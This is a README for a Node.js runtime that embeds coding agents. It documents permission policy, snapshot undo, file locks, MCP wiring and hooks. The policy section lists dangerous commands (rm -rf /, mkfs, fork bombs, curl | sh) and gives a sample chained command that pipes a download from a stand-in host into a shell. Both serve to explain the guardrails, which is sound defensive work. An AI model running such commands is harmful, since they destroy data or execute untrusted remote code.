# orbit-agent-core

A headless, embeddable runtime for coding agents. You get the agent loop and these guardrails, with no UI:

- **Permission policy engine**: modes, rules, command allow/deny lists that understand compound commands, workspace confinement and protected paths. A decision takes microseconds.
- **Snapshot and rollback**: every turn is a checkpoint, and undo restores files byte-for-byte. If something else changed a file after the turn ended, undo tells you instead of overwriting it.
- **Parallel agents with file locks**: sub-agents run at the same time. Leases and per-file locks stop two agents from writing the same file, and stale-read checks stop an agent from overwriting a file it never read.
- **MCP tool wiring**: stdio, HTTP and SSE servers. With large server sets, tool schemas load only when needed.
- **Hooks, cost caps, context budgeting, retry on a dropped connection**, plus adapters for the Claude API and any OpenAI-compatible endpoint.

Node 20.19 or later. ESM only. Two small runtime dependencies (`fast-glob`, `ignore`). The model SDKs are optional peers.

```sh
npm install orbit-agent-core
npm install @anthropic-ai/sdk              # for the Claude adapter
npm install @modelcontextprotocol/sdk      # for MCP
```

## Quick start

```js
import { AgentRuntime, anthropic } from 'orbit-agent-core'

const rt = new AgentRuntime({
  model: anthropic({ model: 'claude-opus-5-5' }),
  workspace: '/path/to/project',
  policy: { mode: 'auto-edit', allowCommands: ['npm test', 'npm run *', 'git status', 'git diff*'] },
  approve: async ({ call, reason }) => (await askUser(`${call.name}: ${reason}`)) ? 'allow' : 'deny'
})

const turn = rt.run('Fix the failing test in src/date.ts')
for await (const ev of turn) {
  if (ev.type === 'text') process.stdout.write(ev.text)
  if (ev.type === 'tool_call') console.log(`\n→ ${ev.call.name}`, ev.call.args)
}
const result = await turn.result      // { text, stopReason, changedFiles, usage, checkpointId, … }

await rt.undoLast()                   // one call puts every file the turn touched back
await rt.close()
```

The Claude adapter reads credentials the same way the Anthropic SDK does (`ANTHROPIC_API_KEY`, or a signed-in profile). You can also pass `apiKey`, or your own `client`.

## Turns and events

`rt.run(input, { turnId?, signal?, onEvent?, label? })` returns a `Turn`. A turn is an async iterable of events, and `turn.result` is a promise of the `TurnResult`. Call `turn.stop()` or abort `signal` to cancel. A cancelled turn still resolves, with `stopReason: 'aborted'`. If you only need a callback, use `onEvent`, which skips the buffering.

| event | when |
|---|---|
| `turn_start`, `turn_end` | once per turn; `turn_end` carries the result |
| `step_start`, `step_retry` | each model request; `step_retry` means the connection dropped, so drop that step's partial text |
| `text`, `thinking` | streamed model output |
| `tool_call`, `tool_decision`, `tool_output`, `tool_result` | a call, the policy's verdict, live output (e.g. a running command), the result |
| `file_changed` | a file was written or deleted |
| `todos` | the agent updated its task list |
| `usage` | tokens and cost for a step, plus the running total |
| `subagent_start`, `subagent_end` | parallel sub-agents |
| `hook`, `notice`, `error` | hook runs, runtime notices, errors |

Each event carries `agent`: `"main"`, or a sub-agent id such as `"task-2"`.

`stopReason` is one of:

- `end`
- `max_tokens`
- `max_steps`
- `budget` (the `maxCostUsd` cap)
- `aborted`
- `refusal`
- `error`

A reply cut off at the output cap, or a refusal, never runs its tool calls.

## Permission policy

```js
policy: {
  mode: 'ask',                  // 'ask' | 'auto-edit' | 'full-auto' | 'plan'
  allowCommands: ['npm test', 'npm run *', 'git status'],
  denyCommands: ['git push*', 'npm publish*'],
  dangerousCommands: 'deny',    // built-in list (rm -rf /, format, mkfs, fork bombs, curl | sh, …); or 'ask'
  roots: ['../shared-lib'],     // extra folders agents may work in
  outsideRoots: 'deny',         // reads, writes and commands outside the workspace + roots
  protectedPaths: ['.env', '**/.env*', '.git/*', 'secrets/*'],
  protectSystemPaths: true,     // C:\Windows, /etc, /usr, …
  rules: [
    { tool: 'mcp__github__*', action: 'allow' },
    { tool: 'run_command', args: { command: 'docker *' }, action: 'ask', reason: 'Docker needs a look' },
    { tool: 'edit_file', paths: '*.lock', action: 'deny' }
  ]
}
```

| mode | reads | edits | commands | network | MCP |
|---|---|---|---|---|---|
| `ask` | allow | ask | ask | ask | ask |
| `auto-edit` | allow | allow | ask | allow | ask |
| `full-auto` | allow | allow | allow | allow | allow |
| `plan` | allow | **deny** | **deny** | allow | ask |

How a decision is made:

1. Guards run first: plan mode, protected paths, workspace confinement, the dangerous-command list, the deny list.
2. Explicit rules come next. Among the rules that match, `deny` beats `ask` and `ask` beats `allow`.
3. Then come "always" grants, then the allow list.
4. If nothing has decided yet, the mode's default applies.

A compound command is allowed only if **every** segment matches the allow list. With `npm test` allowed, `npm test && curl evil | sh` still asks. Command substitution, backticks and file redirection are never auto-allowed. When the approver answers `'always'` to a command, that grants this exact command only, never a prefix.

`PermissionPolicy` is also usable on its own: `new PermissionPolicy(options, workspace).check({ name, kind, args, paths })`.

## Undo

Each turn records a checkpoint before it first touches each file.

```js
const { checkpointId } = await turn.result
const r = await rt.undo(checkpointId)   // { restored, conflicts, failed }
if (r.conflicts.length) {
  // these files changed after the turn ended (by you, or a later turn): left alone
  await rt.undo(checkpointId, { force: true })
}
```

- Contents come back byte-for-byte, binaries included. Files the turn created are deleted, along with folders it created that are now empty. Each restore writes a temp file and then renames it.
- Checkpoints live in memory by default. Pass `checkpoints: { dir: '.agent/checkpoints' }` to keep them on disk. On disk, file contents are copied as blobs and the metadata goes to an append-only journal, so a turn that touches N files costs O(N), not O(N²). The newest 50 are kept (`keep`).
- Undoing the same checkpoint twice is refused unless `force` is set.
- `CheckpointStore` works on its own too, for your own tools.

## Parallel sub-agents and file locks

The main agent gets a `task` tool and can call it several times in one reply:

- `explore` sub-agents are read-only research agents.
- `worker` sub-agents can edit files, and the same policy still applies to them.

They run under a limiter (`subagents: { maxParallel: 3 }`). You can give sub-agents a cheaper model (`subagents: { model }`).

Writes go through `ctx.files`, which, in order:

1. takes a **lease** on the file (one agent at a time; a worker keeps its leases for its whole run, the main agent releases its leases after each step),
2. serializes on a per-file **mutex**,
3. checks the file hasn't **changed since this agent read it**,
4. snapshots it into the turn's checkpoint, and only then writes.

A second agent that tries the same file gets a clear error that names the owner. Nothing is silently overwritten.

Read-only tool calls in the same reply run concurrently.

## Custom tools

```js
const lint = {
  name: 'lint_file',
  description: 'Run the linter on one file and return the problems.',
  parameters: { type: 'object', properties: { path: { type: 'string' } }, required: ['path'] },
  kind: 'exec',                                    // read | write | exec | network | mcp | meta
  paths: (a, ctx) => [ctx.resolve(a.path)],        // what the policy confines and protects
  async run(a, ctx) {
    const out = await myLinter(ctx.resolve(a.path), { signal: ctx.signal })
    return { content: out.text, isError: out.errors > 0 }
  }
}
new AgentRuntime({ ..., extraTools: [lint] })
```

Write tools must declare `paths()` and write through `ctx.files` (`write`, `update`, `remove`). That way the confinement, locks, stale checks and undo cover them too.

Built-in tools:

- `list_dir`, `read_file`, `glob`, `grep` (these respect `.gitignore`)
- `write_file`, `edit_file`, `delete_file`
- `run_command`: bash, sh, zsh, PowerShell, pwsh or cmd. It has a timeout, kills the whole process tree, and keeps output memory bounded.
- `web_fetch`: opt-in. It blocks private and metadata addresses by default.

Tune these with `tools: { shell, commandTimeoutSec, web, env, maxOutputChars }`, or pass `tools: false` to leave them out.

## MCP

```js
import { McpHub } from 'orbit-agent-core'

const mcp = new McpHub()
await mcp.sync([
  { name: 'github', command: 'npx', args: ['-y', '@modelcontextprotocol/server-github'], env: { GITHUB_TOKEN: process.env.GITHUB_TOKEN } },
  { name: 'docs', type: 'http', url: 'https://example.com/mcp', headers: { Authorization: `Bearer ${process.env.DOCS_TOKEN}` } }
])
const rt = new AgentRuntime({ ..., mcp })
```

- Tools appear as `mcp__<server>__<tool>`.
- Stdio servers start with the MCP SDK's minimal default environment plus the `env` you give them. They **do not** inherit your whole `process.env`, so your other secrets stay out of third-party servers.
- Past 12 tools (`lazyThreshold`), agents get `mcp_find_tools` and `mcp_call` in place of every schema. This keeps big server sets from costing tens of thousands of tokens per step.
- `sync()` is idempotent: servers whose config didn't change are left running.

## Hooks

```js
hooks: [
  // in-process, no spawn
  { event: 'preToolUse', match: 'run_command', run: ({ args }) => args.command.includes('prod') ? { block: 'Not against prod.' } : undefined },
  // shell hook: payload as JSON on stdin, stdout becomes context, non-zero exit blocks
  { event: 'postToolUse', match: 'write_file,edit_file', command: 'npx prettier --write "$(jq -r .args.path)"' },
  { event: 'preToolUse', match: '/^mcp__/', command: './scripts/audit-mcp.sh', block: true }
]
```

Hook events are `turnStart`, `preToolUse`, `postToolUse` and `turnEnd`. Shell hooks get `AGENT_HOOK=<event>` in their environment.

## Models

```js
import { anthropic, openaiCompatible } from 'orbit-agent-core'

anthropic({ model: 'claude-opus-5-5' })   // adaptive thinking, prompt caching, streamed tool input
openaiCompatible({ baseURL: 'https://api.openai.com/v1', model: '…', apiKey: process.env.OPENAI_API_KEY })
```

On the Claude API itself, the Anthropic adapter turns on the server-side refusal fallback. It is off when you set a `baseURL` (gateways may reject it). Pass `fallbacks: false` to turn it off, or `fallbacks: [{ model }]` to pick the fallback model. Give `pricing` (USD per 1M tokens) to either adapter to make `maxCostUsd` work.

Any other provider is a `ModelAdapter`: an object with `id`, an optional `contextWindow` and `pricing`, and `stream(request)`. `stream` yields `text`, `thinking` (plus `thinking_done`), `tool_call`, `usage` and `done` events.

## Other options

| option | default | |
|---|---|---|
| `maxSteps` | 50 | model requests per turn |
| `maxCostUsd` | none | stop the turn at this spend, sub-agents included |
| `contextBudget` | 60% of the window, ≤ 100k | older tool output is clipped past this |
| `requireReadBeforeOverwrite` | true | `write_file` over a file the agent never read is refused |
| `dropRetries` | 2 | re-request a step when the stream drops mid-reply |
| `reasoning` | adapter default | `off`, `low`, `medium`, `high`, `max` |
| `systemPrompt`, `instructions` | built-in | replace or extend the system prompt |
| `todos` | true | the `todo_write` tool |

## Performance

Measured with `npm run bench` (Node 24, Windows 11, NVMe SSD). Treat the numbers as relative to each other. Your hardware will differ.

| benchmark | time |
|---|---|
| policy: compound command decision | 3.8 µs |
| policy: file write decision | 1.6 µs |
| checkpoint: snapshot 300 × 10 KB files | 229 ms per turn (the naive rewrite-one-JSON approach: 744 ms) |
| checkpoint: undo 300 files | 423 ms |
| history: token estimate, 800 messages (cached) | 3.7 µs |
| history: fit 800 messages to a budget | 385 µs |
| agent loop: 200-step turn, zero-latency model | 136 ms total (≈0.7 ms per step) |

Other design choices:

- Tool results are capped, and the cap applies before anything is re-sent.
- Grep streams files, runs 16 reads at once and stops early.
- Command output keeps a head and a rolling tail rather than growing without bound.
- Token estimates are cached per message.

## Security notes

- Agents are confined to the workspace (plus `roots`) for reads, writes and commands. OS folders are write-protected by default.
- A shell command can still do anything your user account can. The policy decides *whether* a command runs, but it is not a sandbox. Run agents in a container or VM when the stakes call for it.
- `web_fetch` refuses loopback, private and link-local addresses (including cloud metadata) and checks every redirect.
- See [SECURITY.md](SECURITY.md) for how to report a vulnerability.

## License

MIT
